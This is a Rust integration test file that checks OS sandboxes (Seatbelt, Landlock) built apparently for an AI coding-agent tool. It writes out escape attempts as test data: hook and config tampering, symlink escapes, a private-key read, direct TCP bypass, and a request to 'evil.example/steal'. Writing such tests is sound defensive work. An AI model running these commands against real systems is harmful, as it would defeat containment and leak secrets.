//! OS-level sandbox enforcement integration tests.
//!
//! Runs real kernel-enforced escape attempts and real toolchain builds on:
//! - macOS (`SeatbeltSandbox` via `/usr/bin/sandbox-exec`)
//! - Linux (`LandlockSandbox` via `landlock` crate + `pre_exec`)

#![cfg(any(target_os = "macos", target_os = "linux"))]

use capy_core::config::SandboxConfig;
use capy_core::sandbox::{SandboxPolicy, SandboxRuntime};
use capy_sandbox::{detect_native, init_sandbox};
use capy_tools::{BashTool, RunTool, exec_in_dir, exec_in_dir_sandboxed};
use serde_json::json;
use std::fs;
use std::net::TcpListener;
use std::path::Path;
use std::sync::Arc;
use std::time::Duration;
use tempfile::TempDir;

const CMD_TIMEOUT: Duration = Duration::from_secs(15);
const BUILD_TIMEOUT: Duration = Duration::from_secs(90);

/// Returns an active native sandbox runtime for `root`, or skips the test cleanly on
/// environments where the host kernel/container explicitly disables the OS sandbox
/// (never silent: prints a clear message to stderr).
fn native_runtime(
    root: &Path,
    config: &SandboxConfig,
    language: Option<&str>,
) -> Option<Arc<SandboxRuntime>> {
    let rt = init_sandbox(root, config, language, None).expect("init_sandbox");
    if !rt.is_enforcing() {
        let msg = format!(
            "live OS sandbox unavailable on this host: {:?}",
            rt.status().warnings()
        );
        if std::env::var_os("CAPY_REQUIRE_LIVE_SANDBOX").is_some() {
            panic!("{msg}");
        }
        eprintln!("SKIPPING live kernel enforcement test: {msg}");
        return None;
    }
    Some(Arc::new(rt))
}

#[tokio::test]
async fn writes_inside_project_succeed_and_outside_writes_are_blocked() {
    let project = TempDir::new().unwrap();
    fs::create_dir_all(project.path().join("src")).unwrap();

    let Some(rt) = native_runtime(project.path(), &SandboxConfig::default(), None) else {
        return;
    };

    // 1. Write inside project (`src/inside.txt` works on both macOS Seatbelt and Linux Landlock).
    let inside = exec_in_dir_sandboxed(
        project.path(),
        "sh",
        &["-c".into(), "echo ok > src/inside.txt".into()],
        CMD_TIMEOUT,
        rt.sandbox(),
        rt.base_policy(),
    )
    .await
    .unwrap();
    assert!(inside.success(), "write inside project failed: {inside:?}");
    assert_eq!(
        fs::read_to_string(project.path().join("src/inside.txt")).unwrap(),
        "ok\n"
    );

    // 2. macOS Seatbelt also allows creating brand-new root-level files directly in project_root.
    #[cfg(target_os = "macos")]
    {
        let root_file = exec_in_dir_sandboxed(
            project.path(),
            "touch",
            &["inside_root.txt".into()],
            CMD_TIMEOUT,
            rt.sandbox(),
            rt.base_policy(),
        )
        .await
        .unwrap();
        assert!(root_file.success(), "root file write failed: {root_file:?}");
        assert!(project.path().join("inside_root.txt").is_file());
    }

    // 3. Write to /tmp/outside MUST be refused by the kernel (private TMPDIR does not unlock /tmp).
    let outside_tmp = format!("/tmp/capy_outside_escape_{}", std::process::id());
    let _ = fs::remove_file(&outside_tmp);
    let escaped = exec_in_dir_sandboxed(
        project.path(),
        "touch",
        std::slice::from_ref(&outside_tmp),
        CMD_TIMEOUT,
        rt.sandbox(),
        rt.base_policy(),
    )
    .await
    .unwrap();
    assert!(
        !escaped.success(),
        "expected /tmp write to be blocked, got: {escaped:?}"
    );
    assert!(
        !Path::new(&outside_tmp).exists(),
        "/tmp escape file was created!"
    );
    let formatted = escaped.format_for_tool();
    assert!(
        formatted.contains("[sandbox note:"),
        "expected sandbox denial note in tool output: {formatted}"
    );

    // 4. Write to another outside directory (sibling TempDir) MUST be refused.
    let outside_dir = TempDir::new().unwrap();
    let outside_file = outside_dir.path().join("escaped.txt");
    let escaped2 = exec_in_dir_sandboxed(
        project.path(),
        "touch",
        &[outside_file.display().to_string()],
        CMD_TIMEOUT,
        rt.sandbox(),
        rt.base_policy(),
    )
    .await
    .unwrap();
    assert!(
        !escaped2.success(),
        "expected sibling outside dir write to be blocked: {escaped2:?}"
    );
    assert!(!outside_file.exists());
}

#[tokio::test]
async fn git_and_capy_are_readable_but_read_only_even_via_symlinks() {
    let project = TempDir::new().unwrap();
    let root = project.path();
    fs::create_dir_all(root.join("src")).unwrap();
    fs::write(root.join("src/main.rs"), "fn main() {}\n").unwrap();
    fs::create_dir_all(root.join(".capy")).unwrap();
    fs::write(
        root.join(".capy/features.json"),
        "{\"features\":[{\"id\":\"F001\",\"passes\":false}]}\n",
    )
    .unwrap();

    // Initialize a real git repo using unsandboxed harness exec.
    for args in [
        vec!["init"],
        vec!["config", "user.name", "Capy Test"],
        vec!["config", "user.email", "capy@example.com"],
        vec!["add", "src/main.rs"],
        vec!["commit", "-m", "init"],
    ] {
        let owned: Vec<String> = args.into_iter().map(String::from).collect();
        let out = exec_in_dir(root, "git", &owned, CMD_TIMEOUT).await.unwrap();
        assert!(out.success(), "git setup failed: {out:?}");
    }

    // Plant a top-level `loop_root -> .` symlink to verify Linux Landlock never grants
    // write access to `project_root` (which would otherwise unlock `.git/` and `.capy/`).
    std::os::unix::fs::symlink(".", root.join("loop_root")).unwrap();

    let Some(rt) = native_runtime(root, &SandboxConfig::default(), None) else {
        return;
    };

    // 1. Reads of `.git` (`git status`, `git diff`, `git log`) and `.capy/features.json` work!
    for (prog, args) in [
        ("git", vec!["status", "--short"]),
        ("git", vec!["diff"]),
        ("git", vec!["log", "-n", "1", "--oneline"]),
        ("cat", vec![".capy/features.json"]),
    ] {
        let owned: Vec<String> = args.into_iter().map(String::from).collect();
        let out = exec_in_dir_sandboxed(
            root,
            prog,
            &owned,
            CMD_TIMEOUT,
            rt.sandbox(),
            rt.base_policy(),
        )
        .await
        .unwrap();
        assert!(
            out.success(),
            "expected read `{prog} {:?}` to succeed: {out:?}",
            owned
        );
    }

    // 2. Direct writes to `.git/` and `.capy/` are refused by the kernel.
    for cmd in [
        "touch .git/hooks/pre-commit",
        "echo hacked >> .capy/features.json",
        "rm .capy/features.json",
        "mv .capy .capy_moved",
    ] {
        let out = exec_in_dir_sandboxed(
            root,
            "sh",
            &["-c".into(), cmd.into()],
            CMD_TIMEOUT,
            rt.sandbox(),
            rt.base_policy(),
        )
        .await
        .unwrap();
        assert!(
            !out.success(),
            "expected protected write `{cmd}` to fail, got: {out:?}"
        );
    }
    assert!(!root.join(".git/hooks/pre-commit").exists());
    assert!(root.join(".capy/features.json").is_file());
    assert!(
        !fs::read_to_string(root.join(".capy/features.json"))
            .unwrap()
            .contains("hacked")
    );

    // 3. Symlink escapes pointing outside project or into `.git` / `.capy` are refused!
    let outside_target = format!("/tmp/capy_symlink_escape_{}", std::process::id());
    let _ = fs::remove_file(&outside_target);
    let sym_cmd = format!("ln -s {outside_target} src/link_out && echo pwn > src/link_out");
    let sym_out = exec_in_dir_sandboxed(
        root,
        "sh",
        &["-c".into(), sym_cmd],
        CMD_TIMEOUT,
        rt.sandbox(),
        rt.base_policy(),
    )
    .await
    .unwrap();
    assert!(
        !sym_out.success(),
        "expected symlink escape outside project to fail: {sym_out:?}"
    );
    assert!(!Path::new(&outside_target).exists());

    let sym_capy = exec_in_dir_sandboxed(
        root,
        "sh",
        &[
            "-c".into(),
            "ln -s ../.capy/features.json src/link_capy && echo pwn >> src/link_capy".into(),
        ],
        CMD_TIMEOUT,
        rt.sandbox(),
        rt.base_policy(),
    )
    .await
    .unwrap();
    assert!(
        !sym_capy.success(),
        "expected symlink escape into .capy to fail: {sym_capy:?}"
    );
    assert!(
        !fs::read_to_string(root.join(".capy/features.json"))
            .unwrap()
            .contains("pwn")
    );
}

#[tokio::test]
async fn sensitive_credential_directory_reads_are_denied_unless_explicitly_allowed() {
    let project = TempDir::new().unwrap();
    let secret_dir = TempDir::new().unwrap();
    let secret_file = secret_dir.path().join("id_ed25519");
    fs::write(&secret_file, "TOP_SECRET_PRIVATE_KEY\n").unwrap();

    let mut policy = SandboxPolicy::for_project(project.path()).unwrap();
    policy
        .denied_read_paths
        .push(secret_dir.path().canonicalize().unwrap());

    let detected = detect_native(&policy);
    if !detected.sandbox.is_enforcing() {
        let msg = format!(
            "live OS sandbox unavailable on this host: {:?}",
            detected.status.warnings()
        );
        if std::env::var_os("CAPY_REQUIRE_LIVE_SANDBOX").is_some() {
            panic!("{msg}");
        }
        eprintln!("SKIPPING sensitive read test: {msg}");
        return;
    }

    // macOS Seatbelt denies reading paths in `denied_read_paths`.
    // Linux Landlock does not grant read access to arbitrary sibling temp dirs at all,
    // so both macOS and Linux block reading `secret_file`!
    let denied = exec_in_dir_sandboxed(
        project.path(),
        "cat",
        &[secret_file.display().to_string()],
        CMD_TIMEOUT,
        detected.sandbox.as_ref(),
        &policy,
    )
    .await
    .unwrap();
    assert!(
        !denied.success(),
        "expected secret file read to be blocked: {denied:?}"
    );
    assert!(!denied.stdout.contains("TOP_SECRET_PRIVATE_KEY"));

    // Granting a single file inside the denied dir via `extra_readable_paths` allows reading
    // that file while keeping sibling files in the same denied dir blocked.
    let other_secret = secret_dir.path().join("other_key");
    fs::write(&other_secret, "OTHER_SECRET\n").unwrap();
    let mut single_file_policy = policy.clone();
    single_file_policy
        .extra_readable_paths
        .push(secret_file.canonicalize().unwrap());

    let allowed = exec_in_dir_sandboxed(
        project.path(),
        "cat",
        &[secret_file.display().to_string()],
        CMD_TIMEOUT,
        detected.sandbox.as_ref(),
        &single_file_policy,
    )
    .await
    .unwrap();
    assert!(
        allowed.success(),
        "expected explicitly allowed single file read to succeed: {allowed:?}"
    );
    assert!(allowed.stdout.contains("TOP_SECRET_PRIVATE_KEY"));

    let sibling_still_denied = exec_in_dir_sandboxed(
        project.path(),
        "cat",
        &[other_secret.display().to_string()],
        CMD_TIMEOUT,
        detected.sandbox.as_ref(),
        &single_file_policy,
    )
    .await
    .unwrap();
    assert!(
        !sibling_still_denied.success(),
        "sibling secret in same denied dir must stay blocked: {sibling_still_denied:?}"
    );
    assert!(!sibling_still_denied.stdout.contains("OTHER_SECRET"));
}

#[tokio::test]
async fn network_off_blocks_tcp_and_allow_network_for_enables_run_only() {
    let project = TempDir::new().unwrap();
    let listener = TcpListener::bind("127.0.0.1:0").unwrap();
    let port = listener.local_addr().unwrap().port();
    let accept_handle = std::thread::spawn(move || {
        // Accept up to 2 connections before exiting.
        for _ in 0..2 {
            let _ = listener.accept();
        }
    });

    let cfg = SandboxConfig {
        enabled: true,
        network: false,
        allow_network_for: vec![vec!["python3".into(), "-c".into()]],
        extra_writable_paths: vec![],
        extra_readable_paths: vec![],
        ..SandboxConfig::default()
    };
    let Some(rt) = native_runtime(project.path(), &cfg, Some("python")) else {
        return;
    };

    // Skip network assertions if running on an older Linux kernel (< ABI v4) that warns no TCP isolation.
    if !rt.status().warnings().is_empty() {
        eprintln!(
            "SKIPPING TCP network assertion (kernel lacks ABI v4 TCP isolation): {:?}",
            rt.status().warnings()
        );
        return;
    }

    let py_connect = format!(
        "import socket; s = socket.create_connection(('127.0.0.1', {port}), timeout=2); s.close(); print('NET_' + 'CONNECTED')"
    );

    // 1. Default network=off via `exec_in_dir_sandboxed` blocks TCP connect!
    let blocked = exec_in_dir_sandboxed(
        project.path(),
        "python3",
        &["-c".into(), py_connect.clone()],
        CMD_TIMEOUT,
        rt.sandbox(),
        rt.base_policy(),
    )
    .await
    .unwrap();
    assert!(
        !blocked.success(),
        "expected TCP connect to be blocked when network=off: {blocked:?}"
    );
    assert!(!blocked.stdout.contains("NET_CONNECTED"));
    assert!(
        blocked.format_for_tool().contains("[sandbox note:"),
        "expected sandbox note on blocked network: {}",
        blocked.format_for_tool()
    );

    // 2. `BashTool` NEVER inherits `allow_network_for` (prevents shell chaining)!
    let bash_tool = BashTool::boxed_in_dir_sandboxed(
        project.path().to_path_buf(),
        CMD_TIMEOUT,
        "bash",
        Arc::clone(&rt),
    );
    let bash_out = bash_tool
        .run(json!({ "command": format!("python3 -c \"{py_connect}\"") }))
        .await
        .unwrap();
    assert!(
        !bash_out.contains("NET_CONNECTED") && bash_out.contains("[sandbox note:"),
        "bash tool must not bypass allow_network_for: {bash_out}"
    );

    // 3. `RunTool` matching `allow_network_for = [["python3", "-c"]]` succeeds!
    let run_tool = RunTool::boxed_in_dir_sandboxed(
        project.path().to_path_buf(),
        CMD_TIMEOUT,
        "run",
        Arc::clone(&rt),
    );
    let run_out = run_tool
        .run(json!({ "program": "python3", "args": ["-c", py_connect] }))
        .await
        .unwrap();
    assert!(
        run_out.contains("exit status: 0") && run_out.contains("NET_CONNECTED"),
        "expected allow_network_for structured run command to connect: {run_out}"
    );

    // Connect once more from host to let the accept thread finish cleanly.
    let _ = std::net::TcpStream::connect(("127.0.0.1", port));
    let _ = accept_handle.join();
}

#[tokio::test]
async fn real_rust_and_python_builds_succeed_inside_sandbox_offline() {
    // 1. Tiny Rust crate compiled & tested offline inside the OS sandbox.
    // Pre-create `Cargo.lock` and `target/` so Linux Landlock's top-level allowlist
    // permits `cargo test --offline` without needing write access to `project_root` itself.
    let rust_dir = TempDir::new().unwrap();
    fs::create_dir_all(rust_dir.path().join("src")).unwrap();
    fs::create_dir_all(rust_dir.path().join("target")).unwrap();
    fs::write(
        rust_dir.path().join("Cargo.toml"),
        "[package]\nname = \"sbx_demo\"\nversion = \"0.1.0\"\nedition = \"2021\"\n",
    )
    .unwrap();
    fs::write(
        rust_dir.path().join("Cargo.lock"),
        "version = 3\n\n[[package]]\nname = \"sbx_demo\"\nversion = \"0.1.0\"\n",
    )
    .unwrap();
    fs::write(
        rust_dir.path().join("src/lib.rs"),
        "pub fn add(a: i32, b: i32) -> i32 { a + b }\n#[cfg(test)]\nmod tests {\n    #[test]\n    fn adds() { assert_eq!(super::add(2, 3), 5); }\n}\n",
    )
    .unwrap();

    let Some(rust_rt) = native_runtime(rust_dir.path(), &SandboxConfig::default(), Some("rust"))
    else {
        return;
    };

    let cargo_out = exec_in_dir_sandboxed(
        rust_dir.path(),
        "cargo",
        &[
            "test".into(),
            "--offline".into(),
            "--target-dir".into(),
            "target".into(),
        ],
        BUILD_TIMEOUT,
        rust_rt.sandbox(),
        rust_rt.base_policy(),
    )
    .await
    .unwrap();
    assert!(
        cargo_out.success(),
        "cargo test inside sandbox failed:\n{}",
        cargo_out.format_for_tool()
    );
    assert!(cargo_out.stdout.contains("1 passed"), "{cargo_out:?}");

    // 2. Tiny Python test suite run offline inside the OS sandbox.
    let py_dir = TempDir::new().unwrap();
    fs::write(
        py_dir.path().join("test_math.py"),
        "import unittest\nclass T(unittest.TestCase):\n    def test_add(self): self.assertEqual(2 + 2, 4)\n",
    )
    .unwrap();
    let Some(py_rt) = native_runtime(py_dir.path(), &SandboxConfig::default(), Some("python"))
    else {
        return;
    };
    let py_out = exec_in_dir_sandboxed(
        py_dir.path(),
        "python3",
        &["-m".into(), "unittest".into(), "discover".into()],
        CMD_TIMEOUT,
        py_rt.sandbox(),
        py_rt.base_policy(),
    )
    .await
    .unwrap();
    assert!(
        py_out.success(),
        "python3 unittest inside sandbox failed:\n{}",
        py_out.format_for_tool()
    );

    // 3. Tiny Go module compiled & tested offline if `go` is installed on PATH.
    if std::process::Command::new("go")
        .arg("version")
        .stdout(std::process::Stdio::null())
        .stderr(std::process::Stdio::null())
        .status()
        .is_ok_and(|s| s.success())
    {
        let go_dir = TempDir::new().unwrap();
        fs::write(
            go_dir.path().join("go.mod"),
            "module example.com/sbxdemo\n\ngo 1.21\n",
        )
        .unwrap();
        fs::write(
            go_dir.path().join("math_test.go"),
            "package sbxdemo\nimport \"testing\"\nfunc TestAdd(t *testing.T) { if 2+2 != 4 { t.Fatal(\"bad\") } }\n",
        )
        .unwrap();
        let Some(go_rt) = native_runtime(go_dir.path(), &SandboxConfig::default(), Some("go"))
        else {
            return;
        };
        let go_out = exec_in_dir_sandboxed(
            go_dir.path(),
            "go",
            &["test".into(), "./...".into()],
            BUILD_TIMEOUT,
            go_rt.sandbox(),
            go_rt.base_policy(),
        )
        .await
        .unwrap();
        assert!(
            go_out.success(),
            "go test inside sandbox failed:\n{}",
            go_out.format_for_tool()
        );
    }
}

#[cfg(target_os = "macos")]
#[tokio::test]
async fn seatbelt_handles_paths_with_spaces_quotes_and_parens() {
    let base = TempDir::new().unwrap();
    let weird = base.path().join("dir \"quoted\" (parens) key=val");
    fs::create_dir_all(&weird).unwrap();

    let Some(rt) = native_runtime(&weird, &SandboxConfig::default(), None) else {
        return;
    };
    let out = exec_in_dir_sandboxed(
        &weird,
        "touch",
        &["hello.txt".into()],
        CMD_TIMEOUT,
        rt.sandbox(),
        rt.base_policy(),
    )
    .await
    .unwrap();
    assert!(out.success(), "weird path failed: {out:?}");
    assert!(weird.join("hello.txt").is_file());
}

#[cfg(target_os = "macos")]
#[tokio::test]
async fn seatbelt_forces_traffic_through_egress_proxy_and_blocks_direct_bypass() {
    use capy_sandbox::proxy::{EgressProxy, EgressProxyConfig};
    use tokio::io::{AsyncReadExt, AsyncWriteExt};
    use tokio::net::TcpListener;

    let project = TempDir::new().unwrap();

    // 1. Mock upstream HTTP server that the proxy allows for `allowed.example`.
    let upstream = TcpListener::bind("127.0.0.1:0").await.unwrap();
    let upstream_addr = upstream.local_addr().unwrap();
    tokio::spawn(async move {
        if let Ok((mut s, _)) = upstream.accept().await {
            let mut buf = [0u8; 1024];
            let _ = s.read(&mut buf).await;
            let _ = s
                .write_all(b"HTTP/1.1 200 OK\r\nContent-Length: 9\r\n\r\nvia-proxy")
                .await;
        }
    });

    // 2. Unrelated local listener representing a direct-connect bypass target.
    let direct_target = TcpListener::bind("127.0.0.1:0").await.unwrap();
    let direct_port = direct_target.local_addr().unwrap().port();

    let proxy_cfg = EgressProxyConfig::new(vec!["allowed.example".into()], vec![80, 443])
        .with_audit_log_path(None)
        .with_test_upstream("allowed.example", upstream_addr);
    let proxy = EgressProxy::start_tcp(proxy_cfg).await.unwrap();
    let proxy_port = proxy.local_addr().unwrap().port();

    let cfg = SandboxConfig {
        allowed_hosts: vec!["allowed.example".into()],
        allowed_ports: vec![80, 443],
        ..SandboxConfig::default()
    };
    let Some(rt) = native_runtime(project.path(), &cfg, Some("python")) else {
        return;
    };
    let policy = rt.base_policy().with_proxy_localhost_port(Some(proxy_port));

    // A) Direct TCP bypass ignoring HTTP_PROXY must fail at the kernel Seatbelt boundary!
    let bypass_script = format!(
        "import socket, sys\ns = socket.socket()\ns.settimeout(2)\ns.connect(('127.0.0.1', {direct_port}))\nprint('BYPASSED')\n"
    );
    let bypass_out = exec_in_dir_sandboxed(
        project.path(),
        "python3",
        &["-c".into(), bypass_script],
        CMD_TIMEOUT,
        rt.sandbox(),
        &policy,
    )
    .await
    .unwrap();
    assert!(
        !bypass_out.success(),
        "direct TCP bypass must fail under Seatbelt proxy-only mode: {bypass_out:?}"
    );
    assert!(!bypass_out.stdout.contains("BYPASSED"));

    // B) Request through injected HTTP_PROXY to allowlisted host succeeds!
    let ok_script = "import os, urllib.request\nassert os.environ.get('HTTP_PROXY')\nprint(urllib.request.urlopen('http://allowed.example/test', timeout=3).read().decode())\n";
    let ok_out = exec_in_dir_sandboxed(
        project.path(),
        "python3",
        &["-c".into(), ok_script.into()],
        CMD_TIMEOUT,
        rt.sandbox(),
        &policy,
    )
    .await
    .unwrap();
    assert!(
        ok_out.success(),
        "allowlisted request through Seatbelt proxy failed: {ok_out:?}"
    );
    assert_eq!(ok_out.stdout.trim(), "via-proxy");

    // C) Request through HTTP_PROXY to unallowlisted host is rejected with 403!
    let denied_script = "import urllib.request, urllib.error\ntry:\n    urllib.request.urlopen('http://evil.example/steal', timeout=3)\n    raise SystemExit(0)\nexcept urllib.error.HTTPError as e:\n    print(e.code)\n    raise SystemExit(0 if e.code == 403 else 2)\n";
    let denied_out = exec_in_dir_sandboxed(
        project.path(),
        "python3",
        &["-c".into(), denied_script.into()],
        CMD_TIMEOUT,
        rt.sandbox(),
        &policy,
    )
    .await
    .unwrap();
    assert!(
        denied_out.success() && denied_out.stdout.trim() == "403",
        "expected 403 from proxy for evil.example: {denied_out:?}"
    );
}
